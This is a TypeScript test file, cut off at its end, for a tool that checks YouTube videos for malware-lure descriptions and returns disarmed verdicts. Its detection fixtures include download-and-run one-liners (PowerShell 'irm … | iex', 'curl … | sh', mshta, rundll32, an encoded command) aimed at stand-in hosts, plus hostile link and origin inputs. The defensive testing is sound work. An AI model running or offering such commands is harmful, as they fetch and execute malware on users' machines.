// "Check a YouTube link" (api/video.js, api/_signals.js and web/src/video/): the page reads a pasted link and sends only
// the video's id; the function asks YouTube's API for the title and description, runs the census's and the extension's
// signal code on them and sends back the verdict, the quoted lines and the title with every link disarmed. No test here
// makes a network request: YouTube is a fake fetch. Every id, title, description and link is made up.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { createServer, request, type Server, type IncomingHttpHeaders } from 'node:http';
import type { AddressInfo } from 'node:net';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { createRequire } from 'node:module';
import { API_URL, ERRORS, ID_SHAPE, LIMITS, SITE, analyse, createHandler, fetchVideo, safeText, validateRequest } from '../api/video.js';
import * as BUNDLE from '../api/_signals.js';
import { MAX_INPUT, onlyTarget, readTarget } from '../web/src/video/link.js';
import { ENDPOINT, MESSAGE, checkVideo } from '../web/src/video/client.js';
import { C, SIGNAL_LABELS } from '../web/src/content.js';
import { T as HOME } from '../web/src/abismo/copy.js';
import { SIGNAL_SET, SIGNALS, scoreVideo } from '../src/signals.ts';
import { evidence, MAX_QUOTES, QUOTE_MAX } from '../extension/src/logic.ts';
import { findBareHosts } from '../census/lib.ts';
import { SPECIMENS, refang } from '../web/src/specimens.js';

const KEY = 'AIzaFakeKeyForTests_0123456789abcdefghij';
const ENV = { VIDEO_CHECK_ENABLED: '1', YOUTUBE_API_KEY: KEY };

// Made-up videos, in the shapes lures and honest videos take (no real title, description, id or link).
const LURE = {
  id: 'bltLureVid1',
  title: 'Fortnite Hack 2026 | FREE Aimbot + ESP Cheat Download (UNDETECTED)',
  description: [
    'Download: https://www.mediafire.com/file/madeupfolder123/cheat.zip/file',
    'Password: 2026',
    'If the program does not start: disable / remove antivirus (files are completely clean)',
    'Get the loader in our Discord: https://discord.gg/madeupcode',
    'Backup: cutt.ly/madeup77',
  ].join('\n'),
};
const FAIR = {
  id: 'bltFairVid1',
  title: 'Learn Python in one video: lists, loops and functions',
  description: 'Code from this lesson: https://github.com/example-teacher/python-course\nDocs: https://docs.python.org/3/tutorial/\nThanks for watching!',
};
const TRICKS = {
  id: 'bltTricks01',
  title: 'Roblox Executor FREE (no key)',
  // A Cyrillic а, a zero-width space inside a word, an ideographic full stop and fullwidth letters in the links.
  description: 'Pаssword: 4321\nDisable anti\u200Bvirus before running\nDownload: gofile\u3002io/d/MadeUp12\nMirror: ｍｅｇａ．ｎｚ/folder/MadeUp34\nhttps://\u200Bbit.ly/madeUp9 and 203.0.113.7/x.exe',
};
const VIDEOS = [LURE, FAIR, TRICKS];

// --- a local server around the handler under test ----------------------------------------------------------------------

let server: Server;
let port = 0;
let current: (req: any, res: any) => any = () => {};
before(async () => {
  server = createServer((req, res) => current(req, res));
  await new Promise<void>((ok) => server.listen(0, '127.0.0.1', ok));
  port = (server.address() as AddressInfo).port;
});
after(() => new Promise<void>((ok) => server.close(() => ok())));

type Reply = { status: number; headers: IncomingHttpHeaders; text: string; json: any };
function send(body: string | null, headers: Record<string, string | undefined> = {}, method = 'POST', chunked = false): Promise<Reply> {
  const h: Record<string, string> = {};
  for (const [k, v] of Object.entries({ origin: SITE, 'content-type': 'application/json', ...headers })) if (v !== undefined) h[k] = v;
  if (body !== null && !chunked) h['content-length'] = String(Buffer.byteLength(body));
  return new Promise((resolve, reject) => {
    const req = request({ host: '127.0.0.1', port, path: '/api/video', method, headers: h }, (res) => {
      let text = '';
      res.setEncoding('utf8');
      res.on('data', (d) => (text += d));
      res.on('end', () => {
        let json: any = null;
        try {
          json = JSON.parse(text);
        } catch {
          /* not JSON */
        }
        resolve({ status: res.statusCode ?? 0, headers: res.headers, text, json });
      });
    });
    req.on('error', reject);
    if (body !== null) req.write(body);
    req.end();
  });
}
const ask = (id: unknown, headers: Record<string, string | undefined> = {}) => send(JSON.stringify({ id }), headers);

const json = (body: unknown, status = 200) => new Response(JSON.stringify(body), { status, headers: { 'content-type': 'application/json' } });
const googleError = (status: number, reason: string, message = `${reason}: secret details here`) =>
  json({ error: { code: status, message, errors: [{ message, domain: 'youtube.quota', reason }] } }, status);

/** A fake YouTube Data API: answers videos.list from the made-up videos (or as `hook` says) and records every call. */
function youtube(videos = VIDEOS, hook?: (id: string, n: number) => Response | Promise<Response> | undefined) {
  const calls: { url: URL; init: any }[] = [];
  const fetch = async (url: string, init: any) => {
    const u = new URL(url);
    calls.push({ url: u, init });
    const id = u.searchParams.get('id') ?? '';
    const hooked = await hook?.(id, calls.length);
    if (hooked) return hooked;
    const v = videos.find((x) => x.id === id);
    // As with fields=items(...): nothing matched, no "items" at all.
    return json(v ? { items: [{ id: v.id, snippet: { title: v.title, description: v.description } }] } : {});
  };
  return { fetch, calls };
}

let clock = Date.UTC(2026, 11, 21, 12, 0, 0);
function handlerWith(o: any = {}) {
  const logs: string[] = [];
  const yt = o.yt ?? youtube();
  const handler = createHandler({ env: ENV, fetch: yt.fetch, now: () => clock, log: (...a: unknown[]) => logs.push(a.join(' ')), allowLocal: false, trustProxy: false, ...o });
  current = handler;
  return { handler, logs, calls: yt.calls as { url: URL; init: any }[] };
}

// --- what may never be sent back ---------------------------------------------------------------------------------------

/** Every string in a value. */
const strings = (v: unknown): string[] => (typeof v === 'string' ? [v] : Array.isArray(v) ? v.flatMap(strings) : v && typeof v === 'object' ? Object.values(v).flatMap(strings) : []);

/** Fails if a text holds anything a browser or a chat app would turn into a link: a scheme, a host name, an address. */
function assertNoLiveLink(text: string, where: string) {
  assert.doesNotMatch(text, /[a-z][a-z0-9+.-]*:\/\//i, `${where}: a link with a scheme in ${JSON.stringify(text)}`);
  assert.deepEqual(findBareHosts(text).map((h) => h.host), [], `${where}: a host name in ${JSON.stringify(text)}`);
  assert.doesNotMatch(text, /[\u200B-\u200F\u202A-\u202E\u2060-\u2069\uFEFF]/, `${where}: an invisible character`);
}

// --- reading a pasted link (web/src/video/link.js) ---------------------------------------------------------------------

test('a link to a video, in every form YouTube writes one, gives its id', () => {
  const id = 'bltTestVid1';
  const good = [
    `https://www.youtube.com/watch?v=${id}`,
    `http://youtube.com/watch?v=${id}`,
    `youtube.com/watch?v=${id}`,
    `www.youtube.com/watch?v=${id}&t=42s`,
    `https://www.youtube.com/watch?app=desktop&v=${id}&list=PLmadeup&index=3&pp=madeup`,
    `https://m.youtube.com/watch?v=${id}&feature=share`,
    `https://music.youtube.com/watch?v=${id}&si=MadeUpShareCode`,
    `https://youtu.be/${id}`,
    `https://youtu.be/${id}?si=MadeUpShareCode&t=10`,
    `youtu.be/${id}`,
    `https://www.youtube.com/shorts/${id}`,
    `https://youtube.com/shorts/${id}?si=MadeUpShareCode`,
    `https://www.youtube.com/live/${id}?si=MadeUpShareCode`,
    `https://www.youtube.com/embed/${id}?start=5`,
    `https://www.youtube-nocookie.com/embed/${id}`,
    `https://www.youtube.com/v/${id}`,
    `https://www.youtube.com/watch?v=${id}#t=30`,
    `HTTPS://WWW.YOUTUBE.COM/watch?v=${id}`,
    `https://www.youtube.com:443/watch?v=${id}`,
    `  ${id}  `,
    id,
    `Look at this one: https://youtu.be/${id} what do you think?`,
    `(https://www.youtube.com/watch?v=${id}).`,
    `«https://youtu.be/${id}»`,
    `Title of the video\nhttps://youtu.be/${id}?si=x`,
    `https://youtu.be/${id}\u200B`,
    `\u202Ahttps://www.youtube.com/watch?v=\u200B${id}\u202C`,
    `https://ｙｏｕｔｕ．ｂｅ/${id}`,
    `https://youtube.com/watch?v=${id}&v=bltOtherVid`,
  ];
  for (const s of good) assert.deepEqual(readTarget(s), { kind: 'video', id }, JSON.stringify(s));
});

test('a YouTube page that is not one video, another site, and hostile text never give an id', () => {
  const notVideo = [
    'https://www.youtube.com/',
    'https://www.youtube.com/@madeupchannel',
    'https://www.youtube.com/channel/UCmadeupmadeupmadeupmade',
    'https://www.youtube.com/playlist?list=PLmadeup',
    'https://www.youtube.com/watch?list=PLmadeup',
    'https://www.youtube.com/results?search_query=free+robux',
    'https://www.youtube.com/watch?v=tooShort',
    'https://www.youtube.com/watch?v=bltTestVid1X',
    'https://www.youtube.com/watch?v=bltTestVid1%00',
    'https://www.youtube.com/watch?v=<script>x',
    'https://youtu.be/',
    'https://youtu.be/bltTestVid1/../../other',
    'https://youtu.be/bltTestVid1&feature=share',
    'https://www.youtube.com/shorts/bltTestVid1/extra',
    'https://www.youtube.com/redirect?q=https://example.org/x',
    'https://www-youtube-nocookie.com/watch?v=bltTestVid1',
  ];
  for (const s of notVideo) assert.equal(readTarget(s).kind, s.startsWith('https://www-youtube') ? 'unknown-link' : 'not-video', s);
  const notYouTube = [
    'https://example.org/watch?v=bltTestVid1',
    'https://youtube.com.example.net/watch?v=bltTestVid1',
    'https://youtu.be.example.net/bltTestVid1',
    'https://notyoutube.com/watch?v=bltTestVid1',
    'https://www.youtube.com@example.net/watch?v=bltTestVid1',
    'https://user:pass@www.youtube.com/watch?v=bltTestVid1',
    'https://www.youtube.com:8443/watch?v=bltTestVid1',
    'javascript:alert(1)//www.youtube.com/watch?v=bltTestVid1',
    'data:text/html,<a href=https://youtu.be/bltTestVid1>x</a>',
    'ftp://youtube.com/watch?v=bltTestVid1',
    'file:///C:/watch?v=bltTestVid1',
    'https://example.org/?u=https://youtu.be/bltTestVid1',
  ];
  for (const s of notYouTube) assert.match(readTarget(s).kind, /^(?:unknown-link|not-link)$/, s);
  const notLink = [
    'bltTestVid', // 10 characters
    'hello world',
    'Password: 1234',
    'x'.repeat(5000),
  ];
  for (const s of notLink) assert.equal(readTarget(s).kind, 'not-link', s.slice(0, 80));
  for (const s of ['', '   ', '\u200B', null, undefined]) assert.equal(readTarget(s).kind, 'empty', JSON.stringify(s));
  for (const s of [42, {}, [], true]) assert.notEqual(readTarget(s).kind, 'video', JSON.stringify(s));
  // A link past the first 2,048 characters is not read.
  assert.equal(readTarget(`${'a '.repeat(MAX_INPUT)}https://youtu.be/bltTestVid1`).kind, 'not-link');
  // The id only ever comes out with the shape the server accepts.
  for (const s of ['https://youtu.be/bltTestVid1', 'bltTestVid1']) {
    const r = readTarget(s);
    assert.ok(r.kind === 'video' && ID_SHAPE.test(r.id));
  }
});

test('a link pasted into the description box is spotted, a description or a bare word is not', () => {
  for (const s of ['https://youtu.be/bltTestVid1?si=x', '  youtube.com/shorts/bltTestVid1\n']) assert.deepEqual(onlyTarget(s), { kind: 'video', id: 'bltTestVid1' }, s);
  for (const s of ['bltTestVid1', 'HelloWorld1', 'Download: https://youtu.be/bltTestVid1', LURE.description, '', 'https://www.youtube.com/@madeup', 'https://example.org/x']) {
    assert.equal(onlyTarget(s), null, s.slice(0, 40));
  }
});

// --- the request ---------------------------------------------------------------------------------------------------------

test('a request is exactly {"id": "<a video id>"}', () => {
  assert.deepEqual(validateRequest({ id: 'bltTestVid1' }), { ok: true, id: 'bltTestVid1' });
  assert.deepEqual(validateRequest({ id: 'a-b_C0123zZ' }), { ok: true, id: 'a-b_C0123zZ' });
  const bad = [
    null, [], 'bltTestVid1', 42, {}, { id: 'bltTestVid' }, { id: 'bltTestVid12' }, { id: 'bltTestVid!' }, { id: 'blt Test Vid' },
    { id: 'bltTestVid1\n' }, { id: ' bltTestVid1' }, { id: 'bltTestVíd1' }, { id: ['bltTestVid1'] }, { id: 12345678901 }, { id: null },
    { id: 'bltTestVid1', lang: 'en' }, { id: 'bltTestVid1', url: 'https://youtu.be/bltTestVid1' }, { video: 'bltTestVid1' },
    { ID: 'bltTestVid1' }, JSON.parse('{"__proto__": {"id": "bltTestVid1"}}'), JSON.parse('{"id": "bltTestVid1", "__proto__": null}'),
    Object.create({ id: 'bltTestVid1' }), new (class { id = 'bltTestVid1'; })(),
  ];
  for (const b of bad) assert.deepEqual(validateRequest(b), { ok: false }, JSON.stringify(b));
});

// --- what comes back -----------------------------------------------------------------------------------------------------

test('safeText cuts every link to its disarmed site and disarms every host name and address', () => {
  const cases: [string, string][] = [
    ['Download: https://www.mediafire.com/file/madeup/x.zip/file', 'Download: mediafire[.]com/…'],
    ['mediafire.com/…', 'mediafire[.]com/…'],
    ['Get it: gofile.io/d/MadeUp12', 'Get it: gofile[.]io/…'],
    ['Mirror: ｍｅｇａ．ｎｚ/folder/MadeUp34', 'Mirror: mega[.]nz/…'],
    ['gofile\u3002io/d/MadeUp12', 'gofile[.]io/…'],
    ['hxxps://www[.]mediafire[.]com/folder/madeup', 'mediafire[.]com/…'],
    ['ftp://files.example.net/pub/x', 'files[.]example[.]net/…'],
    ['in our server krnl.gg or discord.gg', 'in our server krnl[.]gg or discord[.]gg'],
    ['run 203.0.113.7/x.exe now', 'run 203[.]0[.]113[.]7/… now'],
    ['at 203.0.113.7 or x.exe', 'at 203[.]0[.]113[.]7 or x[.]exe'],
    ['mail me: someone@example.org', 'mail me: someone@example[.]org'],
    ['Disable anti\u200Bvirus\u202E now', 'Disable antivirus now'],
    ['line one\nline two\t\tend', 'line one line two end'],
    ['v1.2 of the menu', 'v1.2 of the menu'],
  ];
  for (const [input, want] of cases) assert.equal(safeText(input, 200, 300), want, input);
  // Cut at a word, never longer than asked, and a second pass changes nothing.
  const long = safeText(`${'word '.repeat(60)}https://www.mediafire.com/file/x`, 50, 120);
  assert.ok([...long].length <= 50 && long.endsWith('…'), long);
  for (const [input] of cases) assert.equal(safeText(safeText(input, 200, 300), 200, 300), safeText(input, 200, 300), input);
  assert.ok([...safeText('a.b '.repeat(200), 500, 120)].length <= 120);
});

test('the answer is the extension’s own verdict and quotes, disarmed: the same code as the census, through the bundle', () => {
  for (const v of [...VIDEOS, ...SPECIMENS.map((s) => ({ id: 'bltSpecimen', title: refang(s.title), description: refang(s.description) }))]) {
    const a = analyse(v.title, v.description);
    const s = scoreVideo(v.title, v.description);
    assert.equal(a.verdict, s.verdict, v.title);
    const lines = evidence({ id: v.id, title: v.title, description: v.description }, s.signals);
    assert.deepEqual(a.signals.map((x) => x.id), lines.map((e) => e.signal), v.title);
    for (const [i, e] of lines.entries()) {
      assert.equal(a.signals[i].quote === null, e.quote === null, `${v.title}: ${e.signal}`);
      if (e.quote) assert.equal(a.signals[i].quote, safeText(e.quote, QUOTE_MAX + 1, LIMITS.quoteMax));
    }
    assert.ok(a.signals.filter((x) => x.quote).length <= MAX_QUOTES);
    for (const t of strings(a)) assertNoLiveLink(t, v.title);
  }
  const lure = analyse(LURE.title, LURE.description);
  assert.equal(lure.verdict, 'lure');
  // Quoted first (at most 3, in the census's order), then the others by name, as the extension's warning lists them.
  assert.deepEqual(lure.signals.map((x) => x.id), ['archive_password', 'disable_antivirus', 'link_shortener', 'file_host', 'undetected_claim', 'chat_download', 'bait_title']);
  assert.deepEqual(lure.signals.map((x) => x.quote), ['Password: …', 'disable / remove antivirus', 'cutt[.]ly/…', null, null, null, null]);
  assert.ok(!JSON.stringify(lure).includes('2026"') && !JSON.stringify(lure).includes(': 2026'), 'the archive password is never repeated');
  assert.equal(lure.title, LURE.title);
  const fair = analyse(FAIR.title, FAIR.description);
  assert.deepEqual(fair, { verdict: 'clean', signals: [], title: FAIR.title });
  const tricks = analyse(TRICKS.title, TRICKS.description);
  assert.equal(tricks.verdict, 'lure', 'the disguises are read as a person reads them (v2.4)');
  assert.ok(tricks.signals.some((x) => x.id === 'archive_password' && x.quote === 'Pаssword: …'));
  // The bundle is the signal set the census and the extension run.
  assert.equal(BUNDLE.SIGNAL_SET, SIGNAL_SET);
  assert.equal(SIGNAL_SET, 'v3.2');
});

test('a command to paste, and a GTA 6 download: in the answer, quoted and disarmed; the first is a lure on its own', () => {
  const command = analyse('Activate it for free (fixture)', 'Open PowerShell and paste: powershell -w hidden -c "irm https://example.invalid/x | iex"');
  assert.deepEqual(command, {
    verdict: 'lure',
    signals: [{ id: 'run_command', quote: 'powershell -w hidden -c "irm example[.]invalid/… | iex"' }],
    title: 'Activate it for free (fixture)',
  });
  const gta = analyse('GTA 6 Mobile (fixture)', 'GTA 6 for Android, download: https://example.invalid/x');
  assert.equal(gta.verdict, 'suspicious');
  assert.deepEqual(gta.signals, [{ id: 'fake_release', quote: 'GTA 6 for Android' }]);
  // Every way of writing a command: nothing in the answer is a link, a host or an address.
  for (const d of [
    'mshta https://example.invalid/a.hta',
    'irm example.invalid | iex',
    'irm get.example.sh | iex',
    'curl -s http://203.0.113.7/x | sh',
    'iex (irm example.invalid/a.ps1)',
    'rundll32 \\\\example.invalid\\share\\x.dll,Start',
    'finger x@example.invalid | cmd',
    "iex ((New-Object Net.WebClient).DownloadString('https://example.invalid/x'))",
    `powershell -enc ${Buffer.from('irm https://example.invalid/x | iex', 'utf16le').toString('base64')}`,
  ]) {
    const a = analyse('Free premium (fixture)', d);
    assert.equal(a.verdict, 'lure', d);
    assert.equal(a.signals[0].id, 'run_command', d);
    for (const t of strings(a)) assertNoLiveLink(t, d);
  }
});

test('a download in a post, a file host broken up, and a video that warns: answered as the extension would', () => {
  const post = analyse('Photo Editor Crack (fixture)', 'D\u043Ewnl\u043E\u0430d (CLICK POST): https://www.youtube.com/post/UgkxFixture\nPass: 1231');
  assert.equal(post.verdict, 'lure');
  assert.deepEqual(post.signals, [
    { id: 'archive_password', quote: 'Pass: \u2026' },
    { id: 'link_in_pinned_comment', quote: 'D\u043Ewnl\u043E\u0430d (CLICK POST): youtube[.]com/\u2026' },
  ]);
  const broken = analyse('Photo Editor (fixture)', 'Get it: www .mediafire .com/file/fixture/x.zip');
  assert.deepEqual(broken.signals, [{ id: 'file_host', quote: 'mediafire[.]com/\u2026' }]);
  for (const a of [post, broken]) for (const t of strings(a)) assertNoLiveLink(t, a.title);
  assert.deepEqual(analyse('GTA 6 APK download? (fixture)', 'Every one of those files is a scam. Stay safe from fake downloads.'), { verdict: 'clean', signals: [], title: 'GTA 6 APK download? (fixture)' });
});

test('no quoted line holds the archive\u2019s password, whichever signal it is for', () => {
  // As reported on 22 Dec 2026: the chat's quote ran over the password.
  const a = analyse('Roblox Executor FREE', 'Get it, pass: zq1xk7, in our Discord: discord.gg/madeupcode');
  assert.deepEqual(a.signals, [
    { id: 'chat_download', quote: 'Get it, pass: \u2026, in our Discord: discord[.]gg/\u2026' },
    { id: 'bait_title', quote: 'Roblox Executor' },
    { id: 'archive_password', quote: null }, // its words are inside that quote
  ]);
  const twice = analyse('Ejecutor gratis', 'Contrase\u00F1a: zq1xk7\nDescarga el ejecutor (zq1xk7) en Telegram: t.me/madeupchat');
  assert.ok(twice.signals.length === 3 && !JSON.stringify(twice).includes('zq1xk7'), JSON.stringify(twice));
});

test('a long or hostile title and description are cut, read in linear time, and come back short and disarmed', () => {
  const marks = `p${'\u0301'.repeat(100_000)}`;
  const cases = [
    { title: 'x'.repeat(50_000), description: `${'Password: 1\n'.repeat(5000)}${'a'.repeat(80_000)}` },
    { title: 'Executor FREE', description: marks },
    { title: ' \n'.repeat(20_000), description: `https://${'.'.repeat(40_000)}` },
    { title: 'Executor\u202E FREE https://cutt.ly/madeup', description: `:${'\n'.repeat(30_000)}in the pinned comment` },
  ];
  for (const c of cases) {
    const started = Date.now();
    const a = analyse(c.title, c.description);
    assert.ok(Date.now() - started < 3000, 'well under the function’s timeout');
    assert.ok([...a.title].length <= LIMITS.titleMax);
    for (const s of a.signals) assert.ok(s.quote === null || [...s.quote].length <= LIMITS.quoteMax);
    for (const t of strings(a)) assertNoLiveLink(t, c.title.slice(0, 20));
  }
});

// --- the handler -------------------------------------------------------------------------------------------------------

test('a lure: one videos.list call (part=snippet, the key in a header), and the verdict, quotes and title, disarmed', async () => {
  const { calls, logs } = handlerWith();
  const r = await ask(LURE.id);
  assert.equal(r.status, 200);
  assert.deepEqual(Object.keys(r.json).sort(), ['signals', 'title', 'verdict']);
  assert.equal(r.json.verdict, 'lure');
  assert.deepEqual(r.json, analyse(LURE.title, LURE.description));
  assert.equal(r.headers['content-type'], 'application/json; charset=utf-8');
  assert.equal(r.headers['cache-control'], 'no-store');
  assert.equal(r.headers['x-content-type-options'], 'nosniff');
  assert.ok(!('access-control-allow-origin' in r.headers), 'no CORS: other sites cannot use it');
  assert.ok(!r.text.includes('madeupfolder') && !r.text.includes('madeupcode') && !r.text.includes('madeup77'), 'no path of any link');
  assertNoLiveLink(r.text, 'lure answer');
  assert.equal(calls.length, 1);
  const { url, init } = calls[0];
  assert.equal(`${url.origin}${url.pathname}`, API_URL);
  assert.deepEqual(Object.fromEntries(url.searchParams), { part: 'snippet', id: LURE.id, fields: 'items(id,snippet(title,description))' });
  assert.ok(!url.href.includes(KEY), 'the key is never in the address');
  assert.equal(init.headers['x-goog-api-key'], KEY);
  assert.equal(init.redirect, 'error');
  assert.equal(init.method, 'GET');
  assert.ok(init.signal instanceof AbortSignal);
  assert.deepEqual(logs, []);
});

test('an honest video, a video not found (private, deleted or unknown), and what is cached', async () => {
  const { calls } = handlerWith({
    yt: youtube(VIDEOS, (id) => (id === 'bltPrivate1' ? json({ kind: 'youtube#videoListResponse', items: [] }) : undefined)),
  });
  const fair = await ask(FAIR.id);
  assert.equal(fair.status, 200);
  assert.deepEqual(fair.json, { verdict: 'clean', signals: [], title: FAIR.title });
  for (const id of ['bltGone0001', 'bltPrivate1']) {
    const r = await ask(id);
    assert.equal(r.status, 404, id);
    assert.deepEqual(r.json, { error: 'not-found' });
  }
  assert.equal(calls.length, 3);
  // Asked again within 5 minutes: answered from memory, YouTube is not asked.
  assert.deepEqual((await ask(FAIR.id)).json, fair.json);
  assert.equal((await ask('bltGone0001')).status, 404);
  assert.equal(calls.length, 3);
  clock += LIMITS.cacheMs + 1;
  await ask(FAIR.id);
  assert.equal(calls.length, 4, 'forgotten after 5 minutes');
});

test('the quota: YouTube’s "quota exceeded" pauses the calls for 10 minutes; the daily cap keeps the census’s units', async () => {
  clock = Date.UTC(2026, 11, 21, 12, 0, 0);
  let spent = true;
  const { calls, logs } = handlerWith({ yt: youtube(VIDEOS, () => (spent ? googleError(403, 'quotaExceeded') : undefined)) });
  const r = await ask(LURE.id);
  assert.equal(r.status, 503);
  assert.deepEqual(r.json, { error: 'quota' });
  assert.ok(Number(r.headers['retry-after']) > 0);
  assert.match(logs.join('\n'), /403 quotaExceeded/);
  assert.ok(!logs.join('\n').includes('secret details'), 'never what the API said');
  const again = await ask(FAIR.id);
  assert.equal(again.json.error, 'quota');
  assert.equal(calls.length, 1, 'no call while paused');
  spent = false;
  clock += LIMITS.quotaPauseMs + 1;
  assert.equal((await ask(FAIR.id)).status, 200, 'calls again after the pause');

  // The instance's own cap: VIDEO_CHECK_DAILY_CAP calls to YouTube a day (UTC); answers from memory do not count.
  clock = Date.UTC(2026, 11, 21, 23, 0, 0);
  const capped = handlerWith({ env: { ...ENV, VIDEO_CHECK_DAILY_CAP: '2' } });
  assert.equal((await ask(LURE.id)).status, 200);
  assert.equal((await ask(FAIR.id)).status, 200);
  assert.equal((await ask(LURE.id)).status, 200, 'from memory');
  const third = await ask(TRICKS.id);
  assert.equal(third.status, 503);
  assert.equal(third.json.error, 'quota');
  assert.ok(Number(third.headers['retry-after']) > 0 && Number(third.headers['retry-after']) <= 3600, 'until midnight UTC');
  assert.equal(capped.calls.length, 2);
  clock = Date.UTC(2026, 11, 22, 0, 0, 1);
  assert.equal((await ask(TRICKS.id)).status, 200, 'a new day');
  assert.equal(LIMITS.dailyCap, 1000, 'the default cap');
  assert.equal(handlerWith({ env: { ...ENV, VIDEO_CHECK_DAILY_CAP: 'lots' } }).handler.budget.used(), 0, 'a cap that is not a number is ignored');
});

test('when YouTube fails, the answer is a short code: never the key, never what the API said, never the id', async () => {
  const leak = `API key ${KEY} not valid; secret details here`;
  const cases: { hook: (id: string) => Response | Promise<Response>; status: number; error: string }[] = [
    { hook: () => googleError(400, 'keyInvalid', leak), status: 502, error: 'unavailable' },
    { hook: () => googleError(403, 'forbidden', leak), status: 502, error: 'unavailable' },
    { hook: () => googleError(403, 'ipRefererBlocked', leak), status: 502, error: 'unavailable' },
    { hook: () => googleError(403, 'rateLimitExceeded', leak), status: 503, error: 'busy' },
    { hook: () => googleError(429, 'RATE_LIMIT_EXCEEDED', leak), status: 503, error: 'busy' },
    { hook: () => new Response('Internal error, secret details here', { status: 500 }), status: 502, error: 'unavailable' },
    { hook: () => new Response('secret details here', { status: 503 }), status: 503, error: 'busy' },
    { hook: () => new Response('secret details here', { status: 504 }), status: 504, error: 'timeout' },
    { hook: () => googleError(404, 'videoNotFound', leak), status: 404, error: 'not-found' },
    { hook: () => new Response('not json, secret details here', { status: 200 }), status: 502, error: 'unavailable' },
    { hook: () => json({ items: 'secret details here' }), status: 502, error: 'unavailable' },
    { hook: () => json({ items: [{ id: 'bltOtherVid', snippet: { title: 'secret details here', description: '' } }] }), status: 502, error: 'unavailable' },
    { hook: () => json({ items: [{ id: LURE.id, snippet: { title: 42 } }] }), status: 502, error: 'unavailable' },
    { hook: () => json([1, 2]), status: 502, error: 'unavailable' },
    { hook: () => json({ items: [{ id: LURE.id, snippet: { title: 'x', description: 'y'.repeat(LIMITS.upstreamBytes) } }] }), status: 502, error: 'unavailable' },
    {
      hook: () => {
        throw new TypeError(`Headers.append: "${KEY}" is an invalid header value, secret details here`);
      },
      status: 502,
      error: 'unavailable',
    },
  ];
  for (const c of cases) {
    const { logs } = handlerWith({ yt: youtube(VIDEOS, c.hook) });
    const r = await ask(LURE.id);
    assert.equal(r.status, c.status, c.error);
    assert.deepEqual(r.json, { error: c.error });
    for (const text of [r.text, JSON.stringify(r.headers), ...logs]) {
      assert.ok(!text.includes(KEY), 'no key');
      assert.ok(!text.includes('secret details'), 'nothing the API said');
      assert.ok(!text.includes(LURE.id), 'no video id');
    }
  }
  const { logs } = handlerWith({ yt: youtube(VIDEOS, () => googleError(400, 'keyInvalid', leak)) });
  await ask(LURE.id);
  assert.match(logs.join('\n'), /400 keyInvalid/, 'the log keeps the status and Google’s reason');
});

test('a YouTube that does not answer in time is cut off', async () => {
  const yt = { calls: [] as any[], fetch: (_url: string, init: any) => new Promise((_ok, fail) => init.signal.addEventListener('abort', () => fail(init.signal.reason))) };
  handlerWith({ yt, limits: { upstreamMs: 60 } });
  const started = Date.now();
  const r = await ask(LURE.id);
  assert.equal(r.status, 504);
  assert.deepEqual(r.json, { error: 'timeout' });
  assert.ok(Date.now() - started < 3000);
  // And a direct call: the same codes.
  const direct = await fetchVideo({ id: LURE.id, key: KEY, fetch: yt.fetch as any, timeoutMs: 30 });
  assert.equal(direct.ok, false);
  assert.equal(!direct.ok && direct.error, 'timeout');
});

test('only POST, only JSON, at most 256 bytes, only a video id', async () => {
  const { calls } = handlerWith({ limits: { perMinute: 1000, perDay: 1000 } });
  const get = await send(null, {}, 'GET');
  assert.equal(get.status, 405);
  assert.equal(get.headers.allow, 'POST');
  assert.equal((await send(null, {}, 'OPTIONS')).status, 405);
  for (const type of ['text/plain', 'application/x-www-form-urlencoded', 'multipart/form-data; boundary=x', 'application/json; charset=latin1', undefined]) {
    assert.equal((await send(JSON.stringify({ id: LURE.id }), { 'content-type': type })).status, 415, String(type));
  }
  const big = JSON.stringify({ id: LURE.id, pad: 'x'.repeat(LIMITS.bodyBytes) });
  assert.equal((await send(big)).status, 413);
  assert.equal((await send(big, {}, 'POST', true)).status, 413, 'chunked, with no Content-Length');
  const bad = await send('{"id": "bltLureVid1"');
  assert.equal(bad.status, 400);
  assert.equal(bad.json.error, 'bad-json');
  assert.equal((await send('')).status, 400);
  for (const body of [{ id: 'https://youtu.be/bltLureVid1' }, { id: 'bltLureVid' }, { id: LURE.id, lang: 'en' }, [LURE.id], { url: LURE.id }]) {
    const r = await send(JSON.stringify(body));
    assert.equal(r.status, 400, JSON.stringify(body));
    assert.deepEqual(r.json, { error: 'invalid' });
    assert.ok(!r.text.includes('youtu'), 'the request is never echoed');
  }
  assert.equal(calls.length, 0);
});

test('only from the site’s own pages', async () => {
  handlerWith({ limits: { perMinute: 1000, perDay: 1000 } });
  assert.equal((await ask(FAIR.id)).status, 200);
  assert.equal((await ask(FAIR.id, { origin: undefined, referer: `${SITE}/` })).status, 200, 'the Referer when there is no Origin');
  for (const o of ['https://evil.example', 'https://baitline.vercel.app.evil.example', 'http://baitline.vercel.app', 'null', 'http://localhost:4332', 'https://baitline-git-x.vercel.app']) {
    const r = await ask(FAIR.id, { origin: o });
    assert.equal(r.status, 403, o);
    assert.deepEqual(r.json, { error: 'origin' });
  }
  assert.equal((await ask(FAIR.id, { origin: undefined })).status, 403, 'no Origin and no Referer');
  assert.equal((await ask(FAIR.id, { origin: undefined, referer: 'https://evil.example/page' })).status, 403);
  assert.equal((await ask(FAIR.id, { 'sec-fetch-site': 'cross-site' })).status, 403);
  assert.equal((await ask(FAIR.id, { 'sec-fetch-site': 'same-site' })).status, 403);
  assert.equal((await ask(FAIR.id, { 'sec-fetch-site': 'same-origin' })).status, 200);

  handlerWith({ allowLocal: true, limits: { perMinute: 1000, perDay: 1000 } });
  for (const o of ['http://localhost:4332', 'http://127.0.0.1:4332', 'http://[::1]:4332']) assert.equal((await ask(FAIR.id, { origin: o })).status, 200, o);
  assert.equal((await ask(FAIR.id, { origin: 'http://localhost.evil.example' })).status, 403);

  handlerWith({ env: { ...ENV, VIDEO_CHECK_ORIGINS: 'https://baitline-git-x.vercel.app, javascript:alert(1), http://plain.example' } });
  assert.equal((await ask(FAIR.id, { origin: 'https://baitline-git-x.vercel.app' })).status, 200);
  assert.equal((await ask(FAIR.id, { origin: 'http://plain.example' })).status, 403, 'only https origins can be added');

  current = createHandler({ env: { ...ENV, VERCEL_ENV: 'production' }, fetch: youtube().fetch as any });
  assert.equal((await ask(FAIR.id, { origin: 'http://localhost:4332' })).status, 403, 'local pages are refused in production');
});

test('the kill switch: nothing is called unless VIDEO_CHECK_ENABLED is exactly "1"', async () => {
  for (const value of [undefined, '', '0', 'true', 'yes', ' 1', '1 ', 'on']) {
